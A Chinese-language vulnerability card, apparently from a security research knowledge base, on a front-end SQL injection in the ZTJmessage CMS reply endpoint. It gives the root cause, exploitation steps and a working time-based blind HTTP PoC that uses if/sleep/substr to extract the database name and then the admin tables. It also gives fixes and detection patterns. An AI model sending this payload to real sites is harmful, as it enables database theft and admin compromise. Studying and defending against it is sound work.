---
id: web-generic-sqli-ztjmessage-reply-content-update-time-blind
title: ZTJmessage 前台留言回复 ReplyContent 无过滤拼入 UPDATE：借 Replyinputkey 流程做时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: ztjmessage-reply-content-update-time-blind
aliases:
- ZTJmessage 前台 SQL 注入
- 留言板 ReplyContent 注入
- Replyinputkey
- UPDATE reply 拼接注入
tags:
- php
- sqli
- time-based-blind
- front-end
- cms
- code-audit
- ztjmessage
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V829
  verified_at: '2026-11-15T21:14:18+08:00'
  notes: 已对照原文与截图核对：index.php?action=reply 生成 ReplyInputKey、check_zzs 限 id 纯数字（图29/30/31/33）、CheckPostFun 中 ReplyContent 仅 ToUTF8+CheckOK（图34/35）、up('message',"reply='...'","WHERE id in (...)") 直拼（图36）均与原文一致；图37 的 Burp 请求载荷即卡内 PoC（ReplyContent=1' where id=-1 or if(ascii(substr(database(),1,1))>32,sleep(1.5),0);#），图40 响应 6084ms 佐证延时，原文称执行4条SQL。confidence high 合理。dedup 与后台 edituser 卡入口/sink 不同。原文未声明版本，未设 affected_versions。未验证点：未复现全库拖取。
---

## 一句话结论

ZTJmessage 前台留言回复接口 `index.php?action=reply` 对 `ReplyContent` 只做 `ToUTF8` 与始终返回 true 的 `CheckOK`，随后直接拼进 `UPDATE message SET reply='<ReplyContent>' WHERE id in (...)`；从回复页取得 `Replyinputkey` 后提交闭合单引号的载荷，即可用时间盲注读取数据库。

## 原理

- **入口**：前台 `index.php?action=reply&id=<留言ID>` 进入 `replyAction.class.php`。若 `id` 存在，先 `generate_rand_string(50)` 生成 `$_SESSION['ReplyInputKey']` 并传入 `reply.html` 模板；`id=sel` 时直接显示回复页。
- **id 有过滤**：提交时 `check_zzs($_GET['id'])` 会逐字符与 `"0123456789"` 比对，非数字立即返回 false 并 `exit`，所以 `id` 本身无法注入。
- **ReplyContent 无过滤**：`CheckPostFun` 中 `ReplyContent => array('ToUTF8','CheckOK')`。`ToUTF8` 只做编码转换；`CheckOK` 直接 `return true`（注释明确「用于无需验证的数据」）。对比其它字段都带 `DeleteHtml/strip_tags`，`ReplyContent` 完全没有 SQL/XSS 过滤。
- **sink**：回复保存时用 `$DataBase->up('message', "`reply`='".$UserPostValue['ReplyContent']."'", "WHERE `id` in (".$RepMsgArr.")")`，`ReplyContent` 被包在单引号里但未转义，可用 `'` 闭合后注入；`ReplyMagId` 数组元素拼成 `'1','2'...` 的 id 列表。
- **防 CSRF/防刷的 key 不防注入**：`CheckPostInputKey` 只校验 `Replyinputkey` 长度 50 且为字母数字，值来自回复页（会话生成），攻击者先 GET 回复页抓取该 key 再 POST 即可；它只保证请求来自页面，不改变 `ReplyContent` 的拼接问题。
- **盲注可行性**：回复保存后页面不回显查询结果，但 UPDATE 中的 `if(条件,sleep(1.5),0)` 会延迟响应；文章请求在 `ReplyContent` 中闭合后执行，服务端日志/响应显示执行了 4 条 SQL。

## 触发条件

- 目标为 ZTJmessage CMS，前台留言回复功能开启（`index.php?action=reply` 可访问）。
- `Replyinputkey` 能从回复页/响应中获取并随 POST 一起提交。
- MySQL 数据库，`up()` 直接拼接 `SET` 子句；无 WAF 拦截 `sleep/if/substr`。
- 回复功能不要求登录（文章测试时会话中带 admin，但接口本身在前台 `index.php`）。

## 利用步骤

1. 访问 `index.php?action=reply&id=<存在的留言ID>`，从响应 HTML/表单中提取 `Replyinputkey`。
2. 构造 POST：`action=reply`、`ReplyMagId=<留言ID>`、`MailOption`、`SubmitReply`、`Replyinputkey=<key>`、`ReplyContent=1' where id=-1 or if(ascii(substr(database(),1,1))>32,sleep(1.5),0);#`。
3. 观察响应时间，确认注入；按布尔二分逐字符提取库名、表名、字段。
4. 用同样方式读取管理员表或其它敏感数据，必要时结合后台入口继续利用。

## PoC

```http
POST /ZTJmessage/index.php?action=reply HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

ReplyMagId=<留言ID>&MailOption=<原表单值>&SubmitReply=<原表单值>&Replyinputkey=<50位key>&ReplyContent=1' where id=-1 or if(ascii(substr(database(),1,1))>32,sleep(1.5),0);#
```

说明：`Replyinputkey` 每次需从回复页重新获取；`id=-1` 使 UPDATE 不命中真实留言，避免改坏数据，只保留 `if(...sleep...)` 的时间侧信道。文章截图显示该请求后服务端执行了多条 SQL，确认注入成功。

## 变体与关联

- 变体：`ReplyMagId` 数组元素同样进入 `WHERE id in (...)`，若不走 check_zzs 也可作为二次注入点。
- 变体：其它 `CheckPostFun` 中标注 `CheckOK` 的字段（MailOption、AloneMailContent 等）值得逐一确认是否进入 SQL/HTML。
- 关联：[[web-generic-sqli-ztjmessage-admin-edituser-id-time-blind]]（同一 CMS 后台 edituser 的 GET id 盲注，属于不同入口与 sink）。

## 检测与防御

- 修复：`ReplyContent` 使用参数化/预处理写库；`up()` 禁止拼接 `SET` 子句；对输入做长度与字符白名单。
- 校验函数：`CheckOK` 这类「永远 true」的函数不应被当作过滤；`Replyinputkey` 只做防重放，不能替代 SQL 转义。
- 检测：`ReplyContent` 中出现单引号、`or if(`、`sleep(`、`substr(`、`information_schema`；回复接口出现异常延时与大量请求。
- 防御：数据库账号最小权限；WAF 对 `sleep/benchmark` 等时间函数做拦截；留言回复功能若无需匿名使用则加登录与频率限制。
